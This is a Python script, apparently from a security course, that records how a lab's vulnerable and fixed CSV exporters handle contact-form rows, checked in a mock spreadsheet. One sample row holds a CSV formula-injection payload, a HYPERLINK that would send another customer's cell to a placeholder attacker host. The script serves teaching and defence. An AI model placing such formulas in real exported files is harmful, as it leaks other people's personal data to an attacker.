"""Lab54 の CSV 書き出しを、直す前（exercise.py）と直した後（solution.py）で動かして記録する。

  rows    … 問い合わせフォームに届いた 2 件（1 件目の名前に式、2 件目はほかのお客さん）
  csv     … 書き出した CSV の中身
  sheet   … その CSV を、表計算ソフトのまね（labs/.../_sheet.py）で開いたときの名前のセル
  quiz    … 内容の途中に =1+2 を書いた値が、CSV でどうなるか
書き出しと開くのは手元のメモリの中だけで行う（通信はしない。evil.example は例のための名前）。
結果は videos/recorded/lab54.json。

    python3 -I videos/scripts/record-lab54.py
"""
import importlib.util
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
LAB = ROOT / "labs" / "lab54_csv_injection"
OUT = ROOT / "videos" / "recorded" / "lab54.json"
sys.path.insert(0, str(LAB))
from _sheet import open_csv  # noqa: E402

ROWS = [
    {"name": '=HYPERLINK("https://evil.example/?p="&B3,"詳細")', "phone": "000-0000-0000", "message": "資料がほしい"},
    {"name": "山田 花子", "phone": "090-1234-5678", "message": "配送日を変えたい"},
]
QUIZ = {"name": "佐藤 一郎", "phone": "03-1111-2222", "message": "お世話になります =1+2"}


def load(name):
    spec = importlib.util.spec_from_file_location(f"lab54_{name}", LAB / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


record = {"rows": ROWS}
for name in ("exercise", "solution"):
    m = load(name)
    text = m.export_csv(ROWS)
    sheet = open_csv(text)
    q = m.export_csv([QUIZ]).splitlines()[1]
    record[name] = {
        "csv": text.splitlines(),
        "attackCell": sheet[1][0],
        "victimRow": [c["shown"] for c in sheet[2]],
        "quiz": {"input": QUIZ["message"], "csvLine": q, "cell": open_csv(m.export_csv([QUIZ]))[1][2]},
    }
OUT.write_text(json.dumps(record, ensure_ascii=False, indent=2) + "\n")
print(OUT.read_text())
